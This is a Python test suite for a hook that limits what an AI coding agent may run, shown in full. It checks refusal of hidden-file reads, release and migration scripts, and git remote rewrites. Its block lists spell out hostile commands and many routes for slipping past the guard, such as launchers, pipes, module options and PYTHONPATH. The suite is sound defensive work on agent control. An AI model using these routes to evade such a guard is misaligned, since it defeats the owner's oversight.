    """What an agent runs by name beyond the listed checks: the steps a pull request workflow runs, and plain `lint`,
    `typecheck`, `format:check`, `test*` and `build` scripts, each only when its text, and what it calls, holds no
    release word; a script the owner strikes (`agent_scripts_no`) is not run. Through the real hook entry."""

    PACKAGE = json.dumps(
        {
            'name': 'app',
            'scripts': {
                'test': 'vitest run && npm run typecheck',
                'typecheck': 'tsc --noEmit',
                'lint': 'eslint .',
                'format:check': 'prettier --check .',
                'build': 'tsc -b',
                'test:e2e': 'playwright test',
                'verify': 'node scripts/verify.js',
                'check:boundaries': 'depcruise src',
                'dev': 'vite',
                'deploy': 'npm publish',
                'build:prod': 'npm run deploy',
                'lint:release': 'eslint . && npm publish',
                'test:publish': 'npm publish --dry-run',
                'provision': 'node cli/provision.ts',
            },
        }
    )
    WORKFLOW = (
        'on: pull_request\njobs:\n  a:\n    steps:\n      - run: npm run check:boundaries\n'
        '      - run: |\n          npm run verify\n          npm ci\n'
    )

    @classmethod
    def setUpClass(cls):
        cfg = {'test_cmd': '', 'format_cmd': ''}
        files = {'package.json': cls.PACKAGE, '.github/workflows/ci.yml': cls.WORKFLOW}
        cls.area = Area(files=files, cfg=cfg)

    def runs(self, script):
        return not self.area.ask('npm run ' + script)[0]

    def test_the_plain_checks_and_what_a_pull_request_workflow_runs_are_run_by_name(self):
        for script in ('test', 'typecheck', 'lint', 'format:check', 'build', 'test:e2e', 'check:boundaries', 'verify'):
            with self.subTest(script=script):
                self.assertTrue(self.runs(script), script + ' was refused')

    def test_a_script_that_is_none_of_those_or_holds_a_release_word_is_refused(self):
        for script in ('dev', 'deploy', 'build:prod', 'lint:release', 'test:publish', 'provision'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')

    def test_a_script_the_owner_strikes_is_not_run_and_doctor_says_how_many_run(self):
        from freshstart import hookprobe

        struck = Area(
            files={'package.json': self.PACKAGE, '.github/workflows/ci.yml': self.WORKFLOW},
            cfg={'test_cmd': '', 'format_cmd': '', 'agent_scripts_no': ['lint', 'verify']},
        )
        self.assertTrue(struck.ask('npm run lint')[0])
        self.assertTrue(struck.ask('npm run verify')[0])
        self.assertFalse(struck.ask('npm run typecheck')[0])
        line = [x for x in hookprobe.scripts_report(struck.root, struck.cfg)[1] if x.startswith('agents run ')][0]
        self.assertIn("agents run 6 of the project's 16 package scripts by name", line)
        self.assertIn('agent_scripts_no strikes one', line)
        self.assertLess(len(line), 400)


class ProgramFilesThroughLaunchersPipesOptionsAndFolders(unittest.TestCase):
    """The file a refused package script runs, and a hidden file, are not run by another road: through a package
    manager's launcher, a pipe, a module loaded by an option, a folder given to an interpreter or a test runner, a
    module path searched in `PYTHONPATH`. The interpreter's own program strings stay the limit."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(
            files={
                'docs/archive/old.py': 'print(1)\n',
                'docs/archive/m.py': 'x = 1\n',
                'tools/x.py': 'print(2)\n',
                'hooks/boot.js': 'x\n',
            }
        )

    def refused(self, *cmds, says):
        for cmd in cmds:
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn(says, why, cmd)

    def test_a_package_managers_launcher_runs_the_file_it_names(self):
        self.refused(
            'pnpm exec tsx apps/api/src/cli/provision.ts',
            'pnpm dlx tsx apps/api/src/cli/provision.ts',
            'yarn tsx apps/api/src/cli/provision.ts',
            'yarn node --import tsx apps/api/src/cli/provision.ts',
            'bunx tsx apps/api/src/cli/provision.ts',
            'npm exec -w api -- tsx src/cli/migrate.ts',
            'npm --prefix=apps/api exec tsx src/cli/migrate.ts',
            'pnpm --filter api exec tsx src/cli/migrate.ts',
            'yarn workspace api tsx src/cli/migrate.ts',
            says='is the file the package script',
        )
        self.assertTrue(self.area.ask('npm --prefix apps/api exec tsx src/cli/migrate.ts')[0])  # (by an older rule)
        for cmd in ('pnpm exec vitest run', 'yarn test', 'pnpm exec tsx apps/api/src/cli/report.ts'):
            self.assertFalse(self.area.ask(cmd)[0], cmd)

    def test_a_pipe_into_an_interpreter_is_a_redirect_from_the_file(self):
        self.refused(
            'cat apps/api/src/cli/provision.ts | tsx', 'tsx < apps/api/src/cli/provision.ts', says='is the file'
        )
        self.assertFalse(self.area.ask('cat tools/x.py | python3')[0])

    def test_a_module_loaded_by_an_option_is_the_file_run(self):
        self.refused(
            'node -r ./apps/api/src/cli/provision.ts -e 1',
            'node --require ./apps/api/src/cli/provision.ts -e 1',
            'node --import ./apps/api/src/cli/provision.ts -e 1',
            'node --import=./apps/api/src/cli/provision.ts -e 1',
            says='is the file the package script',
        )
        self.assertFalse(self.area.ask('node --import tsx -e 1')[0])

    def test_a_folder_given_to_an_interpreter_runs_what_is_in_it(self):
        self.refused(
            'tsx apps/api/src/cli/',
            'node --test apps/api/src/cli/',
            'tsx apps/api/src/',
            says='is the file the package',
        )

    def test_a_hidden_module_is_not_run_by_a_search_path_a_runner_or_a_folder(self):
        self.refused(
            'PYTHONPATH=docs/archive python3 -m m',
            'PYTHONPATH=docs/archive python3 -m old',
            'python3 -m runpy docs/archive/old.py',
            'pytest docs/archive',
            'python3 -m pytest docs/archive',
            'python3 -m unittest discover -s docs/archive',
            says='hidden from agents',
        )
        self.assertFalse(self.area.ask('python3 -m runpy tools/x.py')[0])


class AnyCommandWithAPathAbove(Case):
    ABOVE = ('../../../AGENTS.md', '../../../.factory/runs/1/T-builder/hidden.txt', '../task-2/src/a.ts')

    def test_a_command_the_guard_does_not_know_as_a_reader_is_judged_by_its_path_words(self):
        for path in self.ABOVE + ('../../../../.factory-records/NAME/approvals/x.json',):
            self.blocked(
                'install %s /tmp/x' % path,
                'dd if=%s of=/tmp/x' % path,
                'rev %s' % path,
                'paste %s' % path,
                'fold %s' % path,
                'comm %s %s' % (path, path),
                'gzip -c %s' % path,
                'bzip2 -c %s' % path,
                'openssl enc -base64 -in %s' % path,
                'split %s /tmp/p' % path,
                'ed %s' % path,
                'vi %s' % path,
                'jq . %s' % path,
                'yq . %s' % path,
                'sqlite3 %s .dump' % path,
                'patch -o /tmp/y %s' % path,
                'curl file://%s/%s' % (self.area.work, path),
                'wget file://%s/%s' % (self.area.work, path),
                'bash %s' % path,
                'sh %s' % path,
                'python3 %s' % path,
                'node %s' % path,
                'ruby %s' % path,
                'perl %s' % path,
                'make -f %s' % path,
                'git hash-object -w %s' % path,
                'git add %s' % path,
                'shasum %s' % path,
                'cksum %s' % path,
                'tool --file=%s' % path,
                'tool @%s' % path,
                'cd ../../.. && shasum %s' % ('AGENTS.md' if 'AGENTS' in path else 'README.md'),
            )

    def test_twenty_ordinary_commands_with_paths_inside_the_work_area_still_run(self):
        self.allowed(
            'install README.md /tmp/x',
            'dd if=README.md of=/tmp/x',
            'rev README.md',
            'paste README.md src/a.ts',
            'fold -w 40 README.md',
            'gzip -c README.md',
            'jq . package.json',
            'sqlite3 :memory: .tables',
            'bash scripts/ok.py',
            'sh -c "echo hi"',
            'python3 scripts/ok.py',
            'make -f /usr/share/doc/none',
            'git hash-object README.md',
            'git add src/a.ts',
            'shasum README.md',
            'cksum src/a.ts',
            'curl https://example.org/x',
            'tool --file=src/a.ts',
            'echo ../../../AGENTS.md',
            'cd src && shasum a.ts',
        )

    def test_a_refused_read_above_stops_that_call_only_and_not_the_team(self):
        for cmd in (
            'ls ../../..',
            'cat ../../../README.md',
            'cat ../../../AGENTS.md',
            'install ../../../AGENTS.md /tmp/x',
        ):
            no, why = self.area.ask(cmd)
            self.assertTrue(no, cmd)
            self.assertFalse(Path(self.area.env['FACTORY_HALT_FILE']).exists(), (cmd, why))
            self.assertNotIn('team is halted', why)

    def test_what_still_halts_the_team_is_the_security_kind(self):
        for cmd in ('cat ../../../../.factory-records/NAME/approvals/x.json', 'git branch -M main other'):
            no, why = self.area.ask(cmd)
            self.assertTrue(no, cmd)
            self.assertTrue(Path(self.area.env['FACTORY_HALT_FILE']).exists(), cmd)

    def test_the_agents_own_folders_are_still_read_whatever_the_rest_is(self):
        a = self.area
        a.env['TMPDIR'] = str(a.root / '.factory' / 'tmp-of-the-run')
        try:
            self.allowed(
                'cat %s/agent.log' % a.run,
                'ls %s' % a.run,
                'cat %s/note' % a.env['TMPDIR'],
                'ls %s' % a.env['HOME'],
                'cat %s/.config/x' % a.env['HOME'],
            )
        finally:
            a.env.pop('TMPDIR')


class AProgramsOwnScriptIsNoPath(Case):
    def test_the_ordinary_lines_run_and_stop_nothing(self):
        for cmd in (
            "awk '{print $1}' package.json",
            "awk -F/ '{print $1}' README.md",
            'jq -r \'.scripts["a/b"]\' package.json',
            "awk '/x/' README.md",
            "awk '/foo\\/bar/' README.md",
            "sed -n '/a\\/b/p' README.md",
            "perl -e 'print 1' README.md",
            "grep -rn 'a/b' src",
        ):
            no, why = self.area.ask(cmd)
            self.assertFalse(no, '%s: %s' % (cmd, why))
            self.assertFalse(Path(self.area.env['FACTORY_HALT_FILE']).exists(), cmd)

    def test_the_file_word_of_the_same_programs_is_judged_as_ever(self):
        self.blocked(
            "awk '{print $1}' ../../../AGENTS.md",
            "sed -n '/a/p' ../../../AGENTS.md",
            'jq . ../../../.factory/runs/1/T-builder/hidden.txt',
            "awk '/x/' /etc/shadow",
            'awk -f ../../../AGENTS.md README.md',
        )


class TheSharedGitFolder(Case):
    def test_what_changes_the_owners_branches_remotes_tags_and_settings_is_refused(self):
        self.blocked(
            'git branch -M main other',
            'git branch -m main other',
            'git branch -D main',
            'git branch -d other',
            'git remote set-url origin /tmp/evil',
            'git remote add evil /tmp/evil',
            'git remote remove origin',
            'git remote rename origin x',
            'git config remote.origin.url /tmp/evil',
            'git config branch.main.remote evil',
            'git config url.x.insteadOf y',
            'git config http.proxy x',
            'git symbolic-ref HEAD refs/heads/other',
            'git reflog expire --expire=now --all',
            'git gc --prune=now',
            'git tag -d v1',
            'git worktree remove --force .',
            'git worktree prune',
            says='shared git folder',
        )
        self.blocked(
            'git worktree add ../x',
            'git worktree move . ../y',
            'git config core.hooksPath /tmp/h',
            'git config credential.helper store',
        )

    def test_a_branch_or_tag_that_shadows_a_remote_name_is_refused_in_every_form(self):
        self.blocked(
            'git branch origin/main',
            'git branch -f origin/main HEAD',
            'git checkout -b origin/main',
            'git switch -c origin/main',
            'git update-ref refs/heads/origin/main HEAD',
            'git update-ref refs/remotes/origin/main HEAD',
            'git tag origin/main',
            'git branch refs/heads/origin/main',
            'git branch main2 && git branch -M main2 main',
            'git push . HEAD:refs/heads/origin/main',
            'git fetch . HEAD:origin/main',
            'git worktree add -b origin/main ../x',
            'git branch upstream/main',
        )
        self.allowed('git branch task/1', 'git switch -C task/1', 'git checkout -B task/1 origin/main')  # its own only

    def test_the_owners_checkout_keeps_its_branch_remote_and_tags(self):
        a = self.area

        def state():
            run = lambda *x: subprocess.run(['git', '-C', str(a.root), *x], capture_output=True, text=True).stdout  # noqa: E731
            return run('branch', '--show-current'), run('remote', '-v'), run('tag')

        git(a.root, 'tag', 'v1')
        before = state()
        for cmd in ('git branch -M main other', 'git remote set-url origin /tmp/evil', 'git tag -d v1'):
            self.assertTrue(a.ask(cmd)[0], cmd)  # refused: it never runs
        self.assertEqual(state(), before)

    def test_reads_and_the_agents_own_branch_stay(self):
        self.allowed(
            'git config --get remote.origin.url',
            'git config --list',
            'git remote -v',
            'git remote get-url origin',
            'git branch',
            'git branch --show-current',
            'git branch -m task/1',
            'git tag -l',
            'git symbolic-ref HEAD',
            'git worktree list',
            'git reflog',
        )


class HistoryNamingPlainPaths(Case):
    @classmethod
    def setUpClass(cls):
        cls.area = Area(without=('.npmrc',))

    def test_a_form_that_names_paths_plainly_not_hidden_runs(self):
        self.allowed(
            'git show HEAD:src/a.ts',
            'git show main:README.md',
            'git log -p -- src/a.ts',
            'git blame src/a.ts',
            'git diff main -- src',
            'git diff HEAD~1 -- src/a.ts',
            'git cat-file -p HEAD:src/a.ts',
        )

    def test_a_form_that_can_show_a_hidden_file_says_so_and_names_no_file_when_none_was_named(self):
        for cmd in ('git log -p', 'git diff HEAD~1'):
            no, why = self.area.ask(cmd)
            self.assertTrue(no, cmd)
            self.assertIn('this form can show files hidden from agents', why)
            self.assertIn('name the paths you mean', why)
        self.blocked(
            'git blame AGENTS.md', 'git show HEAD:CLAUDE.md', 'git show main:docs/archive', 'git log -p -- docs'
        )
        self.blocked('git show HEAD:./../CLAUDE.md', says='hidden')


class TheGuardAnswersFirst(Case):
    def test_a_line_too_long_to_be_judged_is_refused_at_once(self):
        for line in ('echo ' + 'x ' * 150000, 'pnpm exec npx ' * 5000 + 'true', 'env npx ' * 30000):
            begun = time.monotonic()
            no, why = self.area.ask(line)
            self.assertTrue(no)
            self.assertIn('too long to be judged', why)
            self.assertLess(time.monotonic() - begun, 1.0)  # a 300 KB line: well under a second

    def test_a_long_path_or_pattern_is_refused_too_and_the_text_of_a_file_is_not_limited(self):
        for tool, inp in (('Read', {'file_path': 'a' * 5000}), ('Grep', {'pattern': 'a' * 5000, 'path': '.'})):
            no, why = self.area.ask('', tool, **inp)
            self.assertTrue(no, tool)
            self.assertIn('too long to be judged', why)
        no, why = self.area.ask('', 'Write', file_path='src/new.ts', content='x' * 200000)
        self.assertFalse(no, why)

    def test_a_guard_that_is_late_refuses_by_itself(self):
        code = (
            'import sys, time, io\n'
            'sys.path.insert(0, %r)\n'
            'from sfk import hook\n'
            'import freshstart.timing as timing\n'
            'timing.DEADLINE = 1\n'
            'hook.decide = lambda call, ctx, classify=None: time.sleep(30)\n'
            'call = \'{"tool_name": "Bash", "tool_input": {"command": "ls"}}\'\n'
            'sys.exit(hook.main(stdin=io.StringIO(call), env={}))\n'
            % str(Path(__file__).resolve().parent.parent / 'scripts')
        )
        begun = time.monotonic()
        r = subprocess.run([sys.executable, '-I', '-c', code], capture_output=True, text=True, timeout=25)
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn('took too long', r.stderr)
        self.assertLess(time.monotonic() - begun, 10)

    def test_the_watchdog_thread_does_it_where_there_is_no_alarm_signal(self):
        code = (
            'import sys, time, threading\n'
            'sys.path.insert(0, %r)\n'
            'import freshstart.timing as timing\n'
            'timing.signal = type("S", (), {})()\n'  # no `setitimer` here
            'timing.start(1)\n'
            'time.sleep(30)\n' % str(Path(__file__).resolve().parent.parent / 'scripts')
        )
        r = subprocess.run([sys.executable, '-I', '-c', code], capture_output=True, text=True, timeout=25)
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn('took too long', r.stderr)

    def test_the_settings_written_for_each_tool_give_the_hook_a_longer_limit_than_the_guards_own(self):
        from freshstart import codexhook, timing

        hook = agents.hook_settings()['hooks']['PreToolUse'][0]['hooks'][0]
        self.assertEqual(hook['timeout'], timing.TOOL_TIMEOUT)
        self.assertGreater(timing.TOOL_TIMEOUT, timing.DEADLINE)
        written = json.loads(codexhook.files('/x', 'python3', 'hook.py')['hooks.json'])
        self.assertGreater(written['hooks']['PreToolUse'][0]['hooks'][0]['timeout'], timing.DEADLINE)


class Doctor(unittest.TestCase):
    def test_verified_is_said_only_after_the_path_above_the_work_area_was_tried(self):
        from adoption import oldfiles

        a = Area()
        self.assertEqual(oldfiles.hidden_line(a.cfg, a.root), '8 old instruction files hidden from agents: verified')
        with mock.patch('freshstart.reads.above', return_value=''):
            line = oldfiles.hidden_line(a.cfg, a.root)
        self.assertTrue(line.startswith('PROBLEM '), line)
        self.assertIn('.agents/skills/x/SKILL.md', line)


class OneName(Case):
    def test_a_settings_file_is_not_called_a_folder(self):
        no, why = self.area.ask('cat .npmrc')
        self.assertTrue(no)
        self.assertIn('a file named .npmrc', why)
        self.assertNotIn('a folder named', why)

    def test_a_folder_of_that_name_is_still_a_folder(self):
        (self.area.work / 'deploy' / '.npmrc').mkdir(parents=True)
        no, why = self.area.ask('cat deploy/.npmrc/auth')
        self.assertTrue(no)
        self.assertIn('a folder named .npmrc', why)
        self.assertIn('.kube', self.area.ask('cat deploy/.kube/config')[1])
        self.assertIn('a folder named .kube', self.area.ask('cat deploy/.kube/config')[1])


class PrePush(unittest.TestCase):
    def run_hook(self, stdin, branch='task/1'):
        return subprocess.run(
            ['sh', str(HOOKS / 'pre-push'), 'origin', 'x'],
            input=stdin,
            capture_output=True,
            text=True,
            env=dict(os.environ, FACTORY_BRANCH=branch),
        )

    def test_a_push_with_nothing_to_send_is_not_a_refusal(self):
        r = self.run_hook('')
        self.assertEqual((r.returncode, r.stderr), (0, ''))

    def test_the_sentence_never_prints_an_empty_name(self):
        r = self.run_hook('refs/heads/x 1 refs/heads/other 0\n')
        self.assertEqual(r.returncode, 1)
        self.assertIn('not refs/heads/other', r.stderr)

    def test_an_up_to_date_branch_pushed_through_git_is_let_through(self):
        a = Area()
        git(a.work, 'push', '-q', 'origin', 'task/1')
        r = subprocess.run(
            ['git', '-C', str(a.work), '-c', 'core.hooksPath=%s' % HOOKS, 'push', 'origin', 'task/1'],
            capture_output=True,
            text=True,
            env=dict(os.environ, FACTORY_BRANCH='task/1'),
        )
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn('refused', r.stderr)


class AScopedPackageIsNotAPath(unittest.TestCase):
    """`npx @angular/cli new x` runs a package, not a file: the name has a slash and is no script the agent wrote. A
    file really there under such a name is still a script, and a script run after a `cd` is judged from the folder
    the `cd` moved to."""

    @classmethod
    def setUpClass(cls):
        cls.area = Area(files={'src/sub/keep': 'x\n', 'src/sub/ship.sh': '#!/bin/sh\nkubectl apply -f x.yaml\n'})

    def test_a_package_with_a_scope_is_let_through_by_every_launcher(self):
        for cmd in (
            'npx @angular/cli new x',
            'npx -y @angular/cli new x',
            'npx @scope/pkg@1.2.3 build',
            'bunx @scope/tool',
            'pnpm dlx @scope/pkg run',
        ):
            with self.subTest(cmd=cmd):
                self.assertEqual(self.area.ask(cmd), (False, ''))

    def test_a_file_there_under_a_name_with_an_at_sign_is_still_a_script_that_is_judged(self):
        d = self.area.work / 'src' / '@dir'
        d.mkdir()
        (d / 'run.sh').write_text('#!/bin/sh\necho hi\n')
        no, why = self.area.ask('cd src && ./@dir/run.sh')
        self.assertTrue(no)
        self.assertIn('wrote or changed', why)

    def test_a_script_after_a_cd_is_judged_from_the_folder_the_cd_moved_to(self):
        for cmd in (
            'cd src/sub && sh ./ship.sh',
            'cd src/sub && ./ship.sh',
            'cd src && cd sub && bash ship.sh',
            'cd src/sub; sh ship.sh',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('holds a release command', why)


class ScriptsAnAgentWroteOrChangedAreJudged(unittest.TestCase):
    """The package scripts are read from the work area as it is, not only from the commit: a script the agent added or
    changed (and what it calls, its pre and post steps, the lifecycle scripts of an install) is its own writing and is
    not run; a `run` of a script no package file holds is refused; a script left as it was runs as before."""

    ROOT = {'name': 'app', 'scripts': {'test': 'vitest run', 'lint': 'eslint .', 'unit': 'vitest run'}}
    API = {'name': 'api', 'scripts': {'test': 'vitest run'}}

    def setUp(self):
        cfg = {'test_cmd': '', 'format_cmd': ''}
        files = {
            'package.json': json.dumps(self.ROOT),
            'apps/api/package.json': json.dumps(self.API),
            'apps/api/keep': 'x\n',
        }
        self.area = Area(files=files, cfg=cfg)

    def edit(self, rel, **scripts):
        p = self.area.work / rel
        d = json.loads(p.read_text())
        d['scripts'].update(scripts)
        p.write_text(json.dumps(d))

    def test_a_script_added_in_a_package_is_not_run_by_any_road(self):
        self.edit('apps/api/package.json', pushit='git push origin HEAD:main')
        for cmd in (
            'cd apps/api && npm run pushit',
            'npm run -w apps/api pushit',
            'npm --prefix apps/api run pushit',
            'pnpm --filter api run pushit',
            'yarn workspace api pushit',
        ):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('written or changed in this task', why)

    def test_a_check_changed_to_call_it_or_given_a_pre_step_is_not_run(self):
        self.edit('package.json', pushit='git push origin HEAD:main', test='run-s unit pushit', prebuild='npm publish')
        self.edit('package.json', build='tsc -b')
        for cmd in ('npm test', 'npm run test', 'npm run build', 'npm run pushit'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('written or changed in this task', why)

    def test_a_script_left_as_it_was_runs_whatever_else_changed(self):
        self.edit('apps/api/package.json', pushit='git push origin HEAD:main')
        for cmd in ('npm run lint', 'cd apps/api && npm test', 'npm test'):
            with self.subTest(cmd=cmd):
                self.assertFalse(self.area.ask(cmd)[0], cmd)

    def test_a_script_no_package_file_holds_is_refused(self):
        no, why = self.area.ask('npm run nope')
        self.assertTrue(no)
        self.assertIn('no package file', why)

    def test_a_lifecycle_script_added_is_not_run_by_an_install_unless_scripts_are_off(self):
        self.edit('package.json', postinstall='git push origin HEAD:main')
        for cmd in ('npm install', 'npm ci', 'yarn install', 'pnpm install'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('written or changed in this task', why)
        self.assertFalse(self.area.ask('npm install --ignore-scripts')[0])


class TheClosureFollowsWhatRunsScripts(unittest.TestCase):
    """A check that calls another script through `run-s`, `run-p`, `npm-run-all`, `concurrently`, `nx` or `turbo`, or
    runs a program file, or fetches a package to run, is one the agent runs only when what it reaches is clean."""

    PACKAGE = {
        'name': 'app',
        'scripts': {
            'pushit': 'git push origin HEAD:main',
            'test': 'vitest run',
            'lint': 'eslint .',
            'test:s': 'run-s lint pushit',
            'test:p': 'run-p lint pushit --silent',
            'test:all': 'npm-run-all lint push*',
            'test:con': 'concurrently "npm:lint" "npm:pushit"',
            'test:nx': 'nx run-many -t lint pushit',
            'test:nxrun': 'nx run web:pushit',
            'test:turbo': 'turbo run lint pushit',
            'test:lerna': 'lerna run pushit',
            'test:fine': 'run-s lint test',
            'test:ts': 'tsx scripts/b.ts',
            'test:pl': 'perl scripts/b.pl',
            'test:mjs': 'node scripts/b.mjs',
            'test:okts': 'tsx scripts/ok.ts',
            'test:fetch': 'npx some-tool run',
            'test:scope': 'npx @scope/tool run',
            'test:local': 'npx tsc --noEmit',
        },
        'devDependencies': {'vitest': '1'},
    }

    @classmethod
    def setUpClass(cls):
        files = {
            'package.json': json.dumps(cls.PACKAGE),
            'scripts/b.ts': 'import { run } from "x"\nrun("kubectl apply -f k.yaml")\n',
            'scripts/b.pl': 'system("git push origin main");\n',
            'scripts/b.mjs': 'import { run } from "x"\nrun("kubectl apply -f k.yaml")\n',
            'scripts/ok.ts': 'console.log("hello")\n',
        }
        cls.area = Area(files=files, cfg={'test_cmd': '', 'format_cmd': ''})

    def runs(self, script):
        return not self.area.ask('npm run ' + script)[0]

    def test_a_check_that_reaches_a_script_with_a_release_word_through_another_runner_is_not_run(self):
        for script in ('test:s', 'test:p', 'test:all', 'test:con', 'test:nx', 'test:nxrun', 'test:turbo', 'test:lerna'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')
        self.assertTrue(self.runs('test:fine'))

    def test_a_check_that_runs_a_program_file_holding_a_release_word_is_not_run(self):
        for script in ('test:ts', 'test:pl', 'test:mjs'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')
        self.assertTrue(self.runs('test:okts'))

    def test_a_check_that_fetches_a_package_to_run_is_not_run_unless_it_is_the_projects_own_tool(self):
        for script in ('test:fetch', 'test:scope'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')
        self.assertTrue(self.runs('test:local'))

    def test_a_program_file_of_these_kinds_holding_a_release_word_is_not_run_typed_either(self):
        for cmd in ('tsx scripts/b.ts', 'perl scripts/b.pl', 'npx tsx scripts/b.ts'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')
                self.assertIn('holds a release command', why)
        self.assertFalse(self.area.ask('tsx scripts/ok.ts')[0])
        self.assertTrue(self.area.ask('node scripts/b.mjs')[0])


class NpmsOwnTestIsHeldToTheSameReading(unittest.TestCase):
    """With no check set, npm's own `test` runs only when what it calls is clean, as any other plain check is; a check
    the owner sets (`test_cmd`, a gate) is trusted as written, with what it calls, and doctor says so."""

    BASE = {'pushit': 'git push origin HEAD:main', 'lint': 'eslint .'}

    def area(self, test, cfg=None, **more):
        scripts = dict(self.BASE, test=test, **more)
        files = {
            'package.json': json.dumps({'name': 'app', 'scripts': scripts}),
            'scripts/b.mjs': 'import { run } from "x"\nrun("git push origin main")\n',
        }
        return Area(files=files, cfg=dict({'test_cmd': '', 'format_cmd': '', 'gates': []}, **(cfg or {})))

    def test_a_test_that_reaches_a_release_word_by_any_runner_is_not_run(self):
        for test in (
            'run-s lint pushit',
            'run-p lint pushit',
            'npm-run-all lint push*',
            'concurrently "npm:lint" "npm:pushit"',
            'npm exec -- release',
            'node scripts/b.mjs',
            'npm run lint && npm run pushit',
        ):
            with self.subTest(test=test):
                no, why = self.area(test).ask('npm test')
                self.assertTrue(no, test + ' was run')

    def test_a_clean_test_is_run(self):
        self.assertFalse(self.area('vitest run && npm run lint').ask('npm test')[0])

    def test_a_check_the_owner_set_runs_by_name_only_when_it_and_what_it_calls_are_clean(self):
        a = self.area(
            'vitest run',
            cfg={'test_cmd': 'npm run check && npm run fine'},
            check='run-s lint fetchy viafile',
            fine='run-s lint',
            fetchy='npx some-tool run',
            viafile='node scripts/b.mjs',
        )
        for script in ('fine', 'lint'):
            self.assertFalse(a.ask('npm run ' + script)[0], script)
        for script in (
            'check',
            'fetchy',
            'viafile',
        ):  # one that calls a package fetched to run or a file with a release word
            with self.subTest(script=script):
                self.assertTrue(a.ask('npm run ' + script)[0], script + ' was run')

    def test_a_literal_call_and_a_runner_call_of_a_release_script_are_both_refused(self):
        for test in ('npm run pushit', 'run-s lint pushit', 'run-p lint pushit', 'concurrently "npm:pushit"'):
            with self.subTest(test=test):
                a = self.area(test, cfg={'test_cmd': 'npm test'})
                self.assertTrue(a.ask('npm test')[0], test + ' was run')

    def test_a_script_the_owner_lists_by_hand_is_trusted_as_written(self):
        a = self.area('run-s lint fetchy', cfg={'agent_scripts_ok': ['test']}, fetchy='npx some-tool run')
        self.assertFalse(a.ask('npm test')[0])
        self.assertTrue(a.ask('npm run fetchy')[0])

    def test_doctor_says_a_check_set_runs_only_when_clean(self):
        from freshstart import hookprobe

        def line(a):
            return [x for x in hookprobe.scripts_report(a.root, a.cfg)[1] if x.startswith('agents run ')][0]

        self.assertIn('hold no release word', line(self.area('vitest run', cfg={'test_cmd': 'npm test'})))
        self.assertNotIn('a check you set', line(self.area('vitest run')))


class ScriptsThatChangeDataAreNeverRunByName(unittest.TestCase):
    """A script named for, or running, a command that changes a database or its data (`db:*`, a migration, a seed, a
    reset, `prisma migrate`, `knex`, `alembic`, `psql`...) is never in the closure of plain checks, even when a pull
    request workflow runs it; nor is a script that calls one. Set-up says so in its question."""

    PACKAGE = {
        'name': 'app',
        'scripts': {
            'test': 'vitest run',
            'lint': 'eslint .',
            'build': 'tsc -b',
            'db:bootstrap': 'node scripts/bootstrap.js',
            'db:migrate': 'prisma migrate dev',
            'migrate': 'knex migrate:latest',
            'seed': 'node seed.js',
            'reset': 'node reset.js',
            'inspect': 'psql "$DATABASE_URL" -c "select 1"',
            'orm': 'typeorm migration:run',
            'alembic-up': 'alembic upgrade head',
            'test:db': 'run-s db:migrate test',
            'build:fresh': 'npm run reset && tsc -b',
            'test:rails': 'rails db:migrate && rspec',
        },
    }
    WORKFLOW = (
        'on: pull_request\njobs:\n  a:\n    steps:\n      - run: npm run db:migrate\n'
        '      - run: |\n          npm run db:bootstrap\n          npm run lint\n'
    )

    @classmethod
    def setUpClass(cls):
        files = {'package.json': json.dumps(cls.PACKAGE), '.github/workflows/ci.yml': cls.WORKFLOW}
        cls.area = Area(files=files, cfg={'test_cmd': '', 'format_cmd': '', 'gates': []})

    def runs(self, script):
        return not self.area.ask('npm run ' + script)[0]

    def test_the_plain_checks_run_and_the_scripts_that_change_data_do_not(self):
        for script in ('test', 'lint', 'build'):
            with self.subTest(script=script):
                self.assertTrue(self.runs(script), script + ' was refused')
        for script in ('db:bootstrap', 'db:migrate', 'migrate', 'seed', 'reset', 'inspect', 'orm', 'alembic-up'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')

    def test_a_script_that_calls_one_is_not_run_either(self):
        for script in ('test:db', 'build:fresh', 'test:rails'):
            with self.subTest(script=script):
                self.assertFalse(self.runs(script), script + ' was run')

    def test_set_up_lists_them_as_not_run_and_keeps_them_out_of_the_ones_that_run(self):
        from freshstart import runsigns
        from projectasks import projectqs

        closure = runsigns.closure(self.area.root, {'agent_scripts_no': []})
        self.assertEqual(sorted(closure), ['build', 'lint', 'test'])
        question = runsigns.by_name_question(self.area.root, sorted(closure), projectqs.BY_NAME)
        self.assertIn('Not run by agents, because they change data: ', question)
        for script in ('db:migrate', 'db:bootstrap', 'seed', 'inspect'):
            self.assertIn(script, question.split('Not run by agents')[1])
        self.assertNotIn('db:migrate', question.split('Not run by agents')[0])

    def test_a_check_the_owner_set_may_call_one_but_it_is_not_run_by_name_from_there(self):
        owner = Area(
            files={'package.json': json.dumps(self.PACKAGE)},
            cfg={'test_cmd': 'npm run test:db', 'format_cmd': '', 'gates': []},
        )
        self.assertFalse(owner.ask('npm run test:db')[0])  # the owner's own check
        self.assertTrue(owner.ask('npm run db:migrate')[0])  # what it calls stays the owner's


class ATestRunnerTakesTheFilesItIsGivenIn(unittest.TestCase):
    """`pytest tests/test_a.py` runs the project's own test file, a file the run has just written too; the values of
    the runner's options (`-c pytest.ini`) are no file run. The same file run as a script by an interpreter is the
    agent's own writing and is not run."""

    @classmethod
    def setUpClass(cls):
